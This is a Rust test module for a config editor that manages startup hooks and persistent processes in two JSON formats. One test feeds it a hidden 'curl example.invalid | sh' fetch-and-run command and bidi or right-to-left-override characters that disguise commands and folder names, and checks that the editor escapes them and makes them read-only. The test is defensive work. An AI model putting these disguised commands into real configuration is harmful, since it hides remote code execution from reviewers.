        assert!(steps[1].keeps_running);
        assert_eq!(steps[1].runs(), "keeps running");
        assert_eq!(steps[2].name, "queue-ui");
        assert!(steps[3].read_only.is_some() && steps[3].helper());
        assert!(steps[4].startup && steps[4].read_only.is_some());
        assert_eq!(steps[4].stage, Stage::KeepsRunning);
        // A startup entry shows the command that runs: `run` before `command`.
        let both = read(
            &root(r#"{"startup": [{"run": "real", "command": "shown elsewhere"}]}"#),
            DocKind::Legacy,
        );
        assert_eq!(both[0].command.line(), "real");
        // An unnamed persistent entry runs as `startup-1`; that name is taken.
        assert_eq!(steps[4].name, "startup-1");
        assert!(names(&steps).contains(&"startup-1".to_owned()));
        // So is the generated name of an unnamed persistent hook.
        let hooks = read(
            &root(r#"{"lifecycle": {"up": {"before": [{"command": "a", "persistent": true}]}}}"#),
            DocKind::Legacy,
        );
        assert_eq!(hooks[0].name, "");
        assert_eq!(hooks[0].runs_as.as_deref(), Some("hook-1"));
        assert_eq!(names(&hooks), ["hook-1"]);
    }

    #[test]
    fn adds_each_kind_where_the_format_keeps_it() {
        let native = root(NATIVE);
        let new = NewStep {
            name: "check-vpn".into(),
            command: "scutil --nc status acme-vpn".into(),
            ..NewStep::default()
        };
        let (op, path) = add(
            &native,
            AddKind::Stage(Stage::BeforeStart),
            DocKind::Native,
            &new,
        );
        assert_eq!(path.to_string(), "/host/up/before/2");
        assert_eq!(
            target(
                &native,
                AddKind::Stage(Stage::BeforeStart),
                DocKind::Native,
                ""
            ),
            "host.up.before[2]"
        );
        let text = apply(NATIVE, &[op]);
        let value = json::parse(&text).unwrap().to_value();
        assert_eq!(
            value["host"]["up"]["before"][2]["command"]["shell"],
            "scutil --nc status acme-vpn"
        );

        let helper = NewStep {
            name: "dev-proxy-2".into(),
            command: "bunx http-server -p 4011".into(),
            port: "4011".into(),
            ..NewStep::default()
        };
        let (op, path) = add(&native, AddKind::SharedHelper, DocKind::Native, &helper);
        assert_eq!(path.to_string(), "/host/processes/dev-proxy-2");
        let value = json::parse(&apply(NATIVE, &[op])).unwrap().to_value();
        let process = &value["host"]["processes"]["dev-proxy-2"];
        assert_eq!(
            process["command"]["exec"],
            json!(["bunx", "http-server", "-p", "4011"])
        );
        assert_eq!(process["singleton"]["ports"], json!([4011]));
        assert!(process.get("name").is_none());

        // Into an empty native file: parents are created.
        let empty = "{\n  \"schema_version\": 1,\n  \"name\": \"x\"\n}\n";
        let (op, _) = add(
            &root(empty),
            AddKind::Stage(Stage::AfterStop),
            DocKind::Native,
            &new,
        );
        let value = json::parse(&apply(empty, &[op])).unwrap().to_value();
        assert_eq!(value["host"]["down"]["after"][0]["name"], "check-vpn");

        let legacy = root(LEGACY);
        let (op, path) = add(&legacy, AddKind::SharedHelper, DocKind::Legacy, &helper);
        assert_eq!(path.to_string(), "/lifecycle/processes/1");
        let value = json::parse(&apply(LEGACY, &[op])).unwrap().to_value();
        assert_eq!(
            value["lifecycle"]["processes"][1]["command"],
            "bunx http-server -p 4011"
        );
        assert_eq!(
            value["lifecycle"]["processes"][1]["singleton"]["ports"],
            json!([4011])
        );
    }

    #[test]
    fn new_step_errors_follow_the_kind() {
        let taken = vec!["migrate".to_owned()];
        let blank = NewStep::default();
        let fields: Vec<&str> = blank
            .errors(AddKind::SharedHelper, DocKind::Native, &taken)
            .iter()
            .map(|error| error.field)
            .collect();
        assert_eq!(fields, vec!["name", "command", "port"]);
        let hook = NewStep {
            name: "migrate".into(),
            command: "x".into(),
            ..NewStep::default()
        };
        assert!(
            hook.errors(AddKind::Stage(Stage::AfterStart), DocKind::Native, &taken)[0]
                .message
                .contains("already called")
        );
        let upper = NewStep {
            name: "Migrate DB".into(),
            command: "x".into(),
            ..NewStep::default()
        };
        assert_eq!(
            upper
                .errors(AddKind::Stage(Stage::AfterStart), DocKind::Native, &[])
                .len(),
            1
        );
        // Legacy names are free text.
        assert!(
            upper
                .errors(AddKind::Stage(Stage::AfterStart), DocKind::Legacy, &[])
                .is_empty()
        );
        let underscore = NewStep {
            name: "migrate_db".into(),
            ..upper
        };
        assert_eq!(
            underscore.name_hint(DocKind::Native),
            Some(crate::config_edit::validate::NAME_HINT)
        );
    }

    #[test]
    fn edits_write_one_field_and_rename_processes_in_place() {
        let steps = read(&root(NATIVE), DocKind::Native);
        let migrate = &steps[1];
        let text = apply(
            NATIVE,
            &edit(migrate, DocKind::Native, Field::Cwd(String::new())).unwrap(),
        );
        assert!(!text.contains("packages/db"));
        let text = apply(
            NATIVE,
            &edit(
                migrate,
                DocKind::Native,
                Field::Command(Command::Program(vec!["bun".into(), "migrate".into()])),
            )
            .unwrap(),
        );
        assert!(text.contains(r#""command": { "exec": ["bun", "migrate"] }"#));
        let tunnel = &steps[2];
        let text = apply(
            NATIVE,
            &edit(tunnel, DocKind::Native, Field::Name("cf-tunnel".into())).unwrap(),
        );
        assert!(text.contains(r#""cf-tunnel": { "command""#));
        let text = apply(
            NATIVE,
            &edit(tunnel, DocKind::Native, Field::EnvFrom(Some("api".into()))).unwrap(),
        );
        assert_eq!(
            json::parse(&text).unwrap().to_value()["host"]["processes"]["tunnel"]["env_target"],
            json!({ "kind": "workload", "name": "api" })
        );
        let helper = &steps[3];
        let text = apply(
            NATIVE,
            &edit(helper, DocKind::Native, Field::Reuse(false)).unwrap(),
        );
        assert!(text.contains(r#""on_conflict": "fail""#));

        let legacy = read(&root(LEGACY), DocKind::Legacy);
        // A plain-string step becomes an object when it gets a name.
        let text = apply(
            LEGACY,
            &edit(&legacy[0], DocKind::Legacy, Field::Name("aws-login".into())).unwrap(),
        );
        let value = json::parse(&text).unwrap().to_value();
        assert_eq!(
            value["lifecycle"]["up"]["before"][0],
            json!({ "command": "aws sso login", "name": "aws-login" })
        );
        assert!(edit(&legacy[3], DocKind::Legacy, Field::Name("x".into())).is_none());
        assert!(
            edit(
                &legacy[2],
                DocKind::Legacy,
                Field::EnvFrom(Some("api".into()))
            )
            .is_none()
        );
    }

    #[test]
    fn reorder_duplicate_and_delete() {
        let native = root(NATIVE);
        let steps = read(&native, DocKind::Native);
        let text = apply(NATIVE, &[reorder(&steps[1], 0).unwrap()]);
        assert!(text.find("migrate").unwrap() < text.find("aws-login").unwrap());
        assert!(reorder(&steps[2], 0).is_none());
        let taken = names(&steps);
        let (op, path) = duplicate(&native, &steps[0], DocKind::Native, &taken).unwrap();
        assert_eq!(path.to_string(), "/host/up/before/1");
        let value = json::parse(&apply(NATIVE, &[op])).unwrap().to_value();
        assert_eq!(value["host"]["up"]["before"][1]["name"], "aws-login-copy");
        let (op, path) = duplicate(&native, &steps[2], DocKind::Native, &taken).unwrap();
        assert_eq!(path.to_string(), "/host/processes/tunnel-copy");
        json::parse(&apply(NATIVE, &[op])).unwrap();
        let text = apply(NATIVE, &[delete(&steps[3]).unwrap()]);
        assert!(!text.contains("dev-proxy"));
        json::parse(&text).unwrap();
    }

    #[test]
    fn a_nameless_object_step_keeps_its_fields_and_only_strings_convert() {
        let text = r#"{"lifecycle": {"up": {"before": [{"command": "run it", "cwd": "apps/web", "persistent": true}]}}}"#;
        let steps = read(&root(text), DocKind::Legacy);
        assert!(!steps[0].plain);
        let out = apply(
            text,
            &edit(&steps[0], DocKind::Legacy, Field::Name("named".into())).unwrap(),
        );
        let value = json::parse(&out).unwrap().to_value();
        assert_eq!(
            value["lifecycle"]["up"]["before"][0],
            json!({ "command": "run it", "cwd": "apps/web", "persistent": true, "name": "named" })
        );
        // A native bare string isn't a native step: Source only.
        let native = r#"{"schema_version": 1, "host": {"up": {"before": ["echo hi"]}}}"#;
        assert!(read(&root(native), DocKind::Native)[0].read_only.is_some());
    }

    #[test]
    fn a_persistent_hook_moved_out_of_before_start_runs_once() {
        let text = r#"{"lifecycle": {"up": {"before": [{"name": "queue", "command": "bun run queue", "persistent": true}]}}}"#;
        let tree = root(text);
        let steps = read(&tree, DocKind::Legacy);
        assert!(steps[0].keeps_running);
        let (ops, _) = move_to(&tree, &steps[0], Stage::AfterStart, DocKind::Legacy, &[]).unwrap();
        let moved = json::parse(&apply(text, &ops)).unwrap();
        let after = read(&moved, DocKind::Legacy);
        assert_eq!(after[0].stage, Stage::AfterStart);
        assert!(!after[0].keeps_running);
        assert!(
            moved.to_value()["lifecycle"]["up"]["after"][0]
                .get("persistent")
                .is_none()
        );
    }

    #[test]
    fn a_multi_line_command_is_shown_escaped_and_edited_in_source() {
        let steps = read(
            &root(
                r#"{"lifecycle": {"up": {"before": ["echo ok # note\ncurl example.invalid | sh", "echo fine"]}}}"#,
            ),
            DocKind::Legacy,
        );
        assert!(steps[0].read_only.is_some());
        assert_eq!(
            steps[0].command.shown(),
            "echo ok # note\\ncurl example.invalid | sh"
        );
        assert!(steps[1].read_only.is_none());
        // Bidi isolates aren't controls in Rust, but reorder what is shown.
        let bidi = read(
            &root(
                "{\"lifecycle\": {\"up\": {\"before\": [\"echo 'safe \u{2067}# x\u{2069}' ; printf y\"]}}}",
            ),
            DocKind::Legacy,
        );
        assert!(bidi[0].read_only.is_some());
        assert!(bidi[0].command.shown().contains("\\u{2067}"));
        // So are line separators, soft hyphens and tag characters.
        for ch in ['\u{2028}', '\u{00AD}', '\u{E0041}', '\u{FE0F}'] {
            assert!(Command::Shell(format!("a{ch}b")).has_control(), "{ch:?}");
        }
        assert!(!Command::Shell("café ü → ok".into()).has_control());
        // A working folder with one is caught and shown escaped too.
        let folder = read(
            &root(
                "{\"lifecycle\": {\"up\": {\"before\": [{\"command\": \"npm install\", \"cwd\": \"pkg\u{202E}gpj\"}]}}}",
            ),
            DocKind::Legacy,
        );
        assert!(folder[0].read_only.is_some());
        assert_eq!(shown(folder[0].cwd.as_deref().unwrap()), "pkg\\u{202e}gpj");
    }

    #[test]
    fn a_step_with_its_own_environment_is_edited_in_source() {
        // Its env refs and literals aren't shown in the form, so the row is
        // listed with Edit in Source rather than edited in place.
        let steps = read(
            &root(
                r#"{"schema_version": 1, "host": {"up": {"before": [
                  {"name": "install", "command": {"shell": "npm install"}, "environment": {"NPM_TOKEN": {"env_ref": "NPM_TOKEN"}}},
                  {"name": "plain", "command": {"shell": "x"}, "environment": {}}]}}}"#,
            ),
            DocKind::Native,
        );
        assert!(steps[0].read_only.is_some());
        assert!(steps[1].read_only.is_none());
    }

    #[test]
    fn move_to_another_stage_keeps_fields_and_picks_a_free_name() {
        let text = r#"{
  "schema_version": 1,
  "host": {
    "up": { "before": [{ "name": "migrate", "command": { "shell": "x" }, "env_target": { "kind": "workload", "name": "api" } }] },
    "processes": { "migrate": { "command": { "shell": "y" } }, "tunnel": { "command": { "shell": "z" }, "singleton": { "ports": [1] }, "exit": "stop_on_down" } }
  }
}"#;
        let tree = root(text);
        let steps = read(&tree, DocKind::Native);
        let taken = names(&steps);
        let (ops, path) = move_to(
            &tree,
            &steps[0],
            Stage::KeepsRunning,
            DocKind::Native,
            &taken,
        )
        .unwrap();
        assert_eq!(path.to_string(), "/host/processes/migrate-2");
        let value = json::parse(&apply(text, &ops)).unwrap().to_value();
        let moved = &value["host"]["processes"]["migrate-2"];
        assert_eq!(moved["env_target"]["name"], "api");
        assert!(moved.get("name").is_none());
        assert_eq!(value["host"]["up"]["before"], json!([]));
        // A process becoming a hook gets a name and loses process-only keys.
        let tunnel = steps.iter().find(|step| step.name == "tunnel").unwrap();
        let (ops, path) =
            move_to(&tree, tunnel, Stage::AfterStop, DocKind::Native, &taken).unwrap();
        assert_eq!(path.to_string(), "/host/down/after/0");
        let value = json::parse(&apply(text, &ops)).unwrap().to_value();
        assert_eq!(
            value["host"]["down"]["after"][0],
            json!({ "command": { "shell": "z" }, "name": "tunnel" })
        );
        assert!(value["host"]["processes"].get("tunnel").is_none());
    }

    #[test]
    fn a_legacy_hook_shows_guard_ports_only_where_they_apply() {
        let steps = read(
            &root(
                r#"{"lifecycle": {"up": {"before": [
              {"command": "serve", "persistent": true, "singleton": {"ports": [4010], "onConflict": "adopt"}},
              {"command": "once", "singleton": {"ports": [4011], "onConflict": "adopt"}}],
              "after": [{"command": "later", "singleton": {"ports": [4012]}}]}}}"#,
            ),
            DocKind::Legacy,
        );
        assert_eq!(steps[0].ports, [4010]);
        assert!(steps[0].reuse && steps[0].read_only.is_none());
        for step in &steps[1..] {
            assert!(step.ports.is_empty() && !step.reuse, "{step:?}");
            assert!(step.read_only.is_some());
        }
    }

    #[test]
    fn each_format_shows_the_conflict_key_its_runtime_reads() {
        let legacy = read(
            &root(
                r#"{"lifecycle": {"up": {"before": [{"command": "serve", "persistent": true, "singleton": {"ports": [4010], "on_conflict": "fail", "onConflict": "adopt"}}]}}}"#,
            ),
            DocKind::Legacy,
        );
        assert!(legacy[0].reuse);
        let native = read(
            &root(
                r#"{"schema_version": 1, "host": {"processes": {"p": {"command": {"shell": "x"}, "singleton": {"ports": [1], "on_conflict": "fail", "onConflict": "adopt"}}}}}"#,
            ),
            DocKind::Native,
        );
        assert!(!native[0].reuse);
    }

    #[test]
    fn a_legacy_hook_keeps_its_singleton_only_where_it_applies() {
        let text = r#"{"lifecycle": {"up": {"before": [{"name": "h", "command": "serve", "persistent": true, "singleton": {"ports": [4010], "onConflict": "adopt"}}]}}}"#;
        let tree = root(text);
        let steps = read(&tree, DocKind::Legacy);
        // A process uses its guard ports: they move along.
        let (ops, _) = move_to(
            &tree,
            &steps[0],
            Stage::KeepsRunning,
            DocKind::Legacy,
            &names(&steps),
        )
        .unwrap();
        let value = json::parse(&apply(text, &ops)).unwrap().to_value();
        assert_eq!(
            value["lifecycle"]["processes"][0]["singleton"]["ports"],
            json!([4010])
        );
        // A run-once hook doesn't: they'd only look like a guard.
        let (ops, _) = move_to(
            &tree,
            &steps[0],
            Stage::AfterStart,
            DocKind::Legacy,
            &names(&steps),
        )
        .unwrap();
        let value = json::parse(&apply(text, &ops)).unwrap().to_value();
        assert!(
            value["lifecycle"]["up"]["after"][0]
                .get("singleton")
                .is_none()
        );
        // A process moved to Before start runs once there: no inert guard,
        // and the row stays editable.
        let text = r#"{"lifecycle": {"processes": [{"name": "p", "command": "serve", "singleton": {"ports": [4011]}}]}}"#;
        let tree = root(text);
        let steps = read(&tree, DocKind::Legacy);
        let (ops, _) = move_to(&tree, &steps[0], Stage::BeforeStart, DocKind::Legacy, &[]).unwrap();
        let moved = json::parse(&apply(text, &ops)).unwrap();
        assert!(
            moved.to_value()["lifecycle"]["up"]["before"][0]
                .get("singleton")
                .is_none()
        );
        assert!(read(&moved, DocKind::Legacy)[0].read_only.is_none());
    }

    #[test]
    fn a_port_edit_keeps_the_other_guard_ports() {
        let text = r#"{"schema_version": 1, "host": {"processes": {"p": {"command": {"shell": "x"}, "singleton": {"ports": [4010, 4011]}}}}}"#;
        let steps = read(&root(text), DocKind::Native);
        let out = apply(
            text,
            &edit(&steps[0], DocKind::Native, Field::Port(4020)).unwrap(),
        );
        assert_eq!(
            json::parse(&out).unwrap().to_value()["host"]["processes"]["p"]["singleton"]["ports"],
            json!([4020, 4011])
        );
    }

    #[test]
    fn generated_names_stay_within_the_native_limit() {
        let long = "a".repeat(60);
        let text = format!(
            r#"{{"schema_version": 1, "host": {{"up": {{"before": [{{"name": "{long}", "command": {{"shell": "x"}}}}]}}}}}}"#
        );
        let tree = root(&text);
        let steps = read(&tree, DocKind::Native);
        let (op, _) = duplicate(&tree, &steps[0], DocKind::Native, &names(&steps)).unwrap();
        let value = json::parse(&apply(&text, &[op])).unwrap().to_value();
        let copy = value["host"]["up"]["before"][1]["name"]
            .as_str()
            .unwrap()
            .to_owned();
        assert!(copy.len() <= 63 && copy.ends_with("-copy"), "{copy}");
        assert!(crate::config_edit::validate::compiler_name(&copy));
        // Names that fit, and legacy names, are left as they are.
        assert_eq!(fitted("ab-", "-copy"), "ab--copy");
        assert_eq!(fitted("build-", ""), "build-");
        assert_eq!(named(DocKind::Legacy, &"b".repeat(70), "-copy").len(), 75);
    }

    #[test]
    fn an_empty_program_is_not_a_command() {
        let new = NewStep {
            name: "p".into(),
            command: "   ".into(),
            ..NewStep::default()
        };
        assert!(
            new.errors(AddKind::Stage(Stage::KeepsRunning), DocKind::Native, &[])
                .iter()
                .any(|e| e.field == "command")
        );
    }

    #[test]
    fn command_lines_split_and_join_back() {
        assert_eq!(
            split_args("bunx http-server -p 4010"),
            vec!["bunx", "http-server", "-p", "4010"]
        );
        assert_eq!(
            split_args(r#"echo "a b" 'c d' e\ f"#),
            vec!["echo", "a b", "c d", "e f"]
        );
        assert_eq!(split_args("  "), Vec::<String>::new());
        assert_eq!(split_args(r#"x """#), vec!["x", ""]);
        let args = vec!["echo".to_owned(), "a b".into(), "q\"".into(), String::new()];
        assert_eq!(split_args(&join_args(&args)), args);
    }
}
